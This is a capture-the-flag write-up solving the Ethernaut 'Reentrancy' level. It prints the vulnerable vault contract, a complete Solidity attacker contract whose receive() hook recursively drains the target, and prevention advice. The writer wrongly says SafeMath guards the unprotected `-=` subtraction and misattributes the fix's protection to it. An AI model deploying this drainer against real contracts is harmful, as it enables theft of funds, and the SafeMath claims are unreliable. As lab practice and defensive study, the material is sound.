# [Challenge 10: Reentrancy](https://ethernaut.openzeppelin.com/level/0x2a24869323C0B13Dff24E196Ba072dC790D52479)

The goal of this challenge is to withdraw all the funds from the contract.
```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.6.12;

import "openzeppelin-contracts-06/math/SafeMath.sol";

contract Reentrance {
    using SafeMath for uint256;

    mapping(address => uint256) public balances;

    function donate(address _to) public payable {
        balances[_to] = balances[_to].add(msg.value);
    }

    function balanceOf(address _who) public view returns (uint256 balance) {
        return balances[_who];
    }

    function withdraw(uint256 _amount) public {
        if (balances[msg.sender] >= _amount) {
            (bool result,) = msg.sender.call{value: _amount}("");
            if (result) {
                _amount;
            }
            balances[msg.sender] -= _amount;
        }
    }

    receive() external payable {}
}
```

## 1. Understand.
This contract is a simple vault: it accepts donations and allows users to withdraw their funds. It has its own internal accounting -- `balances` mapping -- which keeps track of how much each user has donated plus how much they have received (`donate()` allows to send money to someone else's account). It also has `receive()` which only accepts funds and does not keep records of donors' accounts.

Since the goal is to steal all funds, let's examine `withdraw()`:
1. It checks that no one can withdraw more than they have. *Does it work though?*
2. It executes transfer via `call` (which is fine).
3. The third check is kinda weird, since... *what is it for?*
4. Then we have accounting subtraction of `_amount` from `balances`.

## 2. Hypothesize.
Now let's try to check if those can potentially be exposable:
1. No one can withdraw more than they have:

    The contract's version is under `0.8.0`, which can lead to under- and overflows in accounting. Can it be exposed then? No, since it uses `SafeMath` for `uint` calculations. *That means, the accounting is safe*.
2. `Call` is fine here in terms of method usage. However, the main issue might happen if there is some second-party problem (like if something happens on the recipient side). *Let's keep that in mind*.
3. As far as I understand, it's basically a useless piece of code, so *skip it*.
4. The math itself is fine, as I said, so, no manipulations with a sudden enourmous value situation.

***But what is the problem then?***

Let's try and create an exposure scenario. After the analysis, I found out that among all four parts of code, the *second* one might be interesting. The recipient may not have a `receive()` function at all or it can contain a dangerous piece of code that can manipulate the atomicity of the transaction.

It's the classic *Reentrancy attack* scenario (just like the name of the challenge).

The point here is that when a contract receives some funds, it can call `withdraw()` (or any similar function) again and again and try to drain as much funds as possible. But, the contract prevents it already -- `SafeMath` would just block that, right? Yes, but only *after* withdrawal happened and only *once*, after the initial call.

I asked ChatGPT to draw a scheme of such attack:
```text
withdraw(1 ETH)       ← waiting for call to return
  └── receive()
       └── withdraw(1 ETH)  ← waiting
            └── receive()
                 └── withdraw(1 ETH) ← waiting
                      └── receive()
                           └── return
                      ← subtract 1 ETH
                 ← return
            ← subtract 1 ETH
       ← return
  ← subtract 1 ETH
```

So, while I receive funds, the contract does not update `balances` -- it waits until the very first transaction passes (which is waiting for all latter ones to pass). Like, `balances` can't "communicate" with itself on deeper levels and just simply waits to check my balance that hasn't been updated, to its perspective, since I initially called `withdraw()`. And if I manage to be not greedy and withdraw no more than my own balance, I can drain the entire contract's funds step by step. 

**Here is the attack:**
1. I need to `donate()` a bit to myself to get my balance accounted -- that will be the limit of a single withdrawal;
2. After that, I initially withraw exacty my balance -- that will be the only manual interaction with `withdraw()`;
3. During withdrawal I need my `receive()` to call `withdraw()` again and again until there is nothing left.

## 3. Attack.
Obviously, here I need a separate pre-funded contract.

**Step 0: Initialization**

Since I interact with another contract, I need to write its interface:
```solidity
interface ITarget {
    function donate(address _to) external payable;
    function balanceOf(address _who) external view returns (uint256);
    function withdraw(uint256 _amount) external;
}
```

Then I declare it and pass its address into `constructor()` (which must be `payable` to accept initial funds):
```solidity
ITarget public target;

constructor(address targetAddress) payable {
    target = ITarget(targetAddress);
}
```

**Step 1: Donation**

As I said, this will set my balance and define the limit of withdrawals:
```solidity
function initialDonate() external {
    target.donate{value: address(this).balance}(address(this));
}
```

**Step 2: Withdraw**

The very first withdrawal that triggers the cycle:
```solidity
function initialWithdraw() external {
    target.withdraw(target.balanceOf(address(this)));
}
```

**Step 3: Reentrancy**

This is where the cycle begins:
```solidity
receive() external payable {
    uint256 myBalance = target.balanceOf(address(this));
    uint256 targetBalance = address(target).balance;

    if (targetBalance >= myBalance) {
        target.withdraw(myBalance);
    } else if (targetBalance > 0) {
        target.withdraw(targetBalance);
    }
}
```

The conditions here check if `targetBalance` went below mine to bypass the first condition: *if (balances[msg.sender] >= _amount)*. If so, I just withdraw the rest.

After deploying the contract with some ETH, calling `donate()` and then `withdraw()`, all the instance's funds have successfully been transferred to my contract. So,

### **Challenge solved.**

P.S. My contract is deployed at [`0xac90262F6d1b8BeC29B7bCa1D23510973a0DF660`](https://sepolia.etherscan.io/address/0xac90262F6d1b8BeC29B7bCa1D23510973a0DF660).

## 4. Prevent.
The main issue here was not the wrong math or a high reliance on the second-party trustworthiness (although that was the cause of malicious actions), but the underestimation of potential exposure scenarious and the wrong coding pattern.

To prevent such an attack (as well as others), one should:
1. Follow the *Checks-Effects-Interactions* pattern, that puts the change-of-state behaviour before any hard actions.

    If only the function had a different order of lines:
    ```solidity
    if (balances[msg.sender] >= _amount) {
        balances[msg.sender] -= _amount; // this one goes before `call`
        (bool result,) = msg.sender.call{value: _amount}("");
    }
    ```
    the attack could have been prevented by `SafeMath` and its underflow control, because it would have already updated `balances` that would throw an error at the very first reentrancy attempt.

2. Implement [ReentrancyGuard by OpenZeppelin](https://docs.openzeppelin.com/contracts/4.x/api/security#ReentrancyGuard).

    It allows to prevent any reentrance at all, wether with or without CEI pattern, so it's considered an ultimate Reentracy preventing mechanism.

## 5. What I learned.
Although I knew about Reentrancy, how it works and how to prevent it (moreover, I wrote such an attack myself with the assistance of AI), I have dived deeper into understanding the process under the hood. For example, the fact that `balances` mapping has not updated, even though all deeper withrawal attempts had passed through it, was indeed a new piece of knowledge I received. This has further emphasized to me just how important the CEI pattern is, and how crucial it is to follow it.